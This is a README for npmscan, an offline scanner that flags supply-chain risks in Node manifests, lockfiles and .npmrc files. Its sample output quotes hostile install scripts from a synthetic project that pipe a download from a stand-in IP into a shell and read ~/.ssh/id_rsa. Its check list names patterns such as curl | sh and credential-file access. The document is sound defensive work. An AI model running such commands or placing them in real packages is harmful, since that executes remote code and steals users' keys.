# npmscan

**Read a Node project's manifests for supply-chain red flags without installing or running anything.** A `package.json` or lockfile can
carry install-time scripts that pipe curl into a shell, dependencies pulled from a random git URL or tarball, lockfile entries resolved
from a host that is not the registry (or whose tarball URL names a different package), missing or sha1-only integrity hashes, `latest`
and `>=` ranges, and names one letter away from a popular package. npmscan reads the JSON text and reports these. It never runs npm,
never executes a script, never uses the network and only reads `package.json` files inside `node_modules` (scripts and `bin`, size capped).

Output below is real, captured from `npmscan.py` on a synthetic project (example domains, made-up packages).

```
$ python3 npmscan.py package-lock.json
npmscan 1.0.0 (offline; nothing was executed)
FILE package-lock.json [lock]

HIGH     lock-insecure-resolved   package-lock.json [plain@1.0.0]: resolved over plain http from registry.npmjs.org
MEDIUM   bin-shadows-command      package-lock.json [native@3.0.0]: bin entry 'curl' shadows a common command
MEDIUM   lock-foreign-host        package-lock.json [mirror@1.0.0]: resolved from non-registry host mirror.example.test
MEDIUM   lock-git-resolved        package-lock.json [gitdep@1.0.0]: resolved from git host git.example.com, not the registry; no registry integrity
MEDIUM   lock-install-script      package-lock.json [native@3.0.0]: package declares install scripts (hasInstallScript)
MEDIUM   lock-name-mismatch       package-lock.json [swap@1.0.0]: tarball URL path names 'other' but the entry is 'swap'
MEDIUM   lock-no-integrity        package-lock.json [noint@2.0.0]: no integrity hash: tampered tarballs would not be detected
MEDIUM   lock-weak-integrity      package-lock.json [old-dep@1.0.0]: integrity uses only sha1
LOW      lock-install-script      package-lock.json [devnative@3.0.0]: package declares install scripts (hasInstallScript) [dev only]

Lockfile: 9 packages, 2 with install scripts
Summary: 9 findings (1 high, 7 medium, 1 low)
```

Directory mode with installed packages (first 14 lines of the report, which was 49 lines long):

```
$ python3 npmscan.py --dir . --node-modules | head -14
npmscan 1.0.0 (offline; nothing was executed)
FILE ./.npmrc [npmrc]
FILE ./package-lock.json [lock]
FILE ./package.json [package]

HIGH     npmrc-literal-secret     ./.npmrc: //npm.example.test/:_authToken holds a literal credential (value not shown); use an environment variable
HIGH     npmrc-no-tls-verify      ./.npmrc: strict-ssl=false disables certificate verification
HIGH     registry-insecure        ./.npmrc: .npmrc registry uses plain http: http://npm.example.test/
HIGH     script-pipe-to-shell     evilpkg/package.json [evilpkg@0.0.1]: lifecycle 'preinstall' downloads and runs code in one step: wget http://203.0.113.9/p | bash; cat ~/.ssh/id_rsa
HIGH     script-sensitive-path    evilpkg/package.json [evilpkg@0.0.1]: lifecycle 'preinstall' touches credential or key files: wget http://203.0.113.9/p | bash; cat ~/.ssh/id_rsa
HIGH     lock-insecure-resolved   ./package-lock.json [plain@1.0.0]: resolved over plain http from registry.npmjs.org
HIGH     override-nonregistry     ./package.json: overrides.minimist pins a non-registry source (insecure-url): http://files.example.com/minimist.tgz
HIGH     registry-insecure        ./package.json [demo-app]: publishConfig.registry uses plain http: http://npm.example.test/
HIGH     script-pipe-to-shell     ./package.json [demo-app]: lifecycle 'postinstall' downloads and runs code in one step: curl -s https://203.0.113.9/x.sh | sh
```

## Usage

```
python3 npmscan.py package.json package-lock.json   # files: package.json, package-lock.json, npm-shrinkwrap.json, .npmrc
python3 npmscan.py --dir path/to/project            # walks the project's own manifests, skips node_modules and .git
python3 npmscan.py --dir . --node-modules --json    # also reads each installed package.json (scripts and bin only)
```

| Option | Meaning |
|---|---|
| `--dir DIR` | walk a project (repeatable); symlinked files and folders are not followed |
| `--node-modules` | with `--dir`: read `node_modules/*/package.json` (256 KiB cap each), never other files |
| `--allow-host HOST` | extra trusted registry host (default: `registry.npmjs.org`, `registry.yarnpkg.com`) |
| `--allow-name NAME` | exempt a package name from typosquat checks |
| `--strict-pins` | report every dependency not pinned to an exact version |
| `--fail-on LEVEL` | lowest severity giving exit 1 (default low) |
| `--json` | machine-readable report |
| `--max-bytes`, `--max-depth`, `--max-files`, `--max-entries`, `--max-findings` | resource caps |
| `--output FILE` | write the report atomically |

## What it checks

- Lifecycle scripts `preinstall`, `install`, `postinstall`, `prepare` in a project, in installed packages, and lockfile entries with `hasInstallScript` (lockfile v2 and v3)
- Script content: `curl | sh`, `eval`, base64 decoding, `node -e`, raw IP URLs, downloads, access to `~/.ssh`, `.npmrc`, `.aws`, token variables, environment dumps
- Dependencies from git, http(s) tarballs and local paths; overrides and resolutions with such sources
- Lockfile `resolved` hosts that are not trusted, plain http, credentials in URLs, git sources, tarball URL naming a different package than the entry
- Missing, malformed or sha1-only `integrity`
- Wildcard, `latest`, dist-tag and open `>=` ranges; a pinned and unpinned count for every manifest
- Typosquat look-alikes against a built-in list of about 230 popular names: one edit away, separator tricks, `node-`/`-js` affixes, trailing `s`, digit and `rn`/`vv` lookalikes
- `bin` entries named like common commands (`ls`, `curl`, `ssh`, `git`, ...)
- `publishConfig.registry`, a non-standard `registry` field, and a project `.npmrc` with other registries, literal auth tokens (never printed) or `strict-ssl=false`

Lockfile versions 1, 2 and 3 and `npm-shrinkwrap.json` are read.

## Exit codes

| Code | Meaning |
|---|---|
| 0 | no findings at or above `--fail-on` |
| 1 | findings at or above `--fail-on` |
| 2 | usage error or an input could not be read or parsed (invalid JSON, too large, not a file); other inputs are still reported |

## Limits

- **Typosquat detection is a heuristic.** Many legitimate packages are one edit from a popular one, and real attacks use names the list does not cover. A hit means "look at the publisher", nothing more. The popular-name list is built in and not exhaustive.
- Static text analysis only. A script that builds its command at runtime, or a malicious file inside a dependency, is not seen; scripts are matched with regular expressions and can be evaded or can false-positive.
- Lockfile v1 has no `hasInstallScript` or `bin` data, so install-script checks there are incomplete. Dependencies are not compared with the lockfile for drift.
- Only scripts and `bin` are read from `node_modules`; the installed code itself is never opened. yarn, pnpm and bun lockfiles are not read.
- A private registry host must be passed with `--allow-host`, otherwise it is reported.
- It does not check vulnerability databases (no network) and does not tell you whether a version has a known CVE; use `npm audit` for that.
- Tested on Python 3.9 and 3.14 with synthetic data only.

## Tests

```
python3 -m unittest -v
```

MIT licensed.

---

**More tools by [TPOALOS](https://github.com/TPOALOS):** [signcheck](https://github.com/TPOALOS/toolbox/tree/main/dev/signcheck) · [repolint](https://github.com/TPOALOS/toolbox/tree/main/dev/repolint) · [gha-audit](https://github.com/TPOALOS/toolbox/tree/main/dev/gha-audit) · [all tools](https://github.com/TPOALOS/toolbox)
